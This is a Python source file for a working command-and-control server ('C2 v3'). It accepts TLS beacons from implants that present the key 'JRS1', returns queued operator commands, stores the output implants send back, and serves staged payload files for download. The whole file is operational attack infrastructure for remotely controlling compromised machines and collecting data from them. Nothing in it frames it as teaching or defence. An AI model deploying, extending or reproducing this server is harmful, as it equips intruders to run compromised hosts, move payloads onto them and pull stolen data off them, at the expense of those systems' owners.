#!/usr/bin/env python3
"""C2 v3 — per-connection TLS, file staging dl=<name>, cmd protocol, thread cap."""
import http.server, socketserver, ssl, urllib.parse, os, time, threading, re

CMD = '/root/jrs_cmd.txt'
OUT = '/root/jrs_out.txt'
LAST = '/root/jrs_last.txt'
CERT = '/root/jrs_c2_cert.pem'
KEY = '/root/jrs_c2_key.pem'
STAGE = '/root/staging'

ACTIVE = 0
LOCK = threading.Lock()
MAX_THREADS = 64

SAFE = re.compile(r'^[A-Za-z0-9._-]{1,64}$')

class H(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'
    def log_message(self, *a): pass
    def end(self, code=200, body=b'', ctype='text/plain'):
        try:
            self.send_response(code)
            self.send_header('Content-Length', str(len(body)))
            self.send_header('Content-Type', ctype)
            self.send_header('Connection', 'close')
            self.end_headers()
            if body and self.command != 'HEAD':
                self.wfile.write(body)
        except Exception:
            pass
        try: self.wfile.flush()
        except Exception: pass
    def do_GET(self):
        global ACTIVE
        try:
            q = urllib.parse.urlparse(self.path)
            p = urllib.parse.parse_qs(q.query)
            b = p.get('b', [''])[0]
            if b != 'JRS1':
                self.end(403); return
            dl = p.get('dl', [''])[0]
            if dl:
                if SAFE.match(dl):
                    fp = os.path.join(STAGE, dl)
                    if os.path.isfile(fp):
                        self.end(200, open(fp, 'rb').read(), 'application/octet-stream')
                        return
                self.end(404); return
            open(LAST, 'w').write(time.strftime('%F %T') + ' beacon-poll')
            if os.path.exists(CMD):
                cmd = open(CMD, encoding='latin1', errors='replace').read().strip()
                if cmd:
                    os.remove(CMD)
                    self.end(200, cmd.encode('latin1', 'replace'))
                    return
            self.end(204)
        finally:
            with LOCK: ACTIVE -= 1
    def do_POST(self):
        global ACTIVE
        try:
            q = urllib.parse.urlparse(self.path)
            p = urllib.parse.parse_qs(q.query)
            if p.get('b', [''])[0] != 'JRS1':
                self.end(403); return
            ln = int(self.headers.get('Content-Length', 0) or 0)
            data = self.rfile.read(ln) if ln else b''
            if data:
                open(OUT, 'wb').write(data[:4*1024*1024])
            self.end(200, b'ok')
        finally:
            with LOCK: ACTIVE -= 1

class S(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True
    request_queue_size = 128
    def process_request(self, request, client_address):
        global ACTIVE
        with LOCK:
            if ACTIVE >= MAX_THREADS:
                try: request.close()
                except Exception: pass
                return
            ACTIVE += 1
        super().process_request(request, client_address)

def wrap_per_conn(srv, ctx):
    def get_request_with_ssl(self):
        sock, addr = super(S, self).get_request()
        sock.settimeout(10)
        try:
            tls = ctx.wrap_socket(sock, server_side=True)
        except Exception:
            try: sock.close()
            except Exception: pass
            raise
        return tls, addr
    S.get_request = get_request_with_ssl

if __name__ == '__main__':
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(CERT, KEY)
    srv = S(('127.0.0.1', 7781), H)
    wrap_per_conn(srv, ctx)
    print('[c2v3] listening 7781', flush=True)
    srv.serve_forever()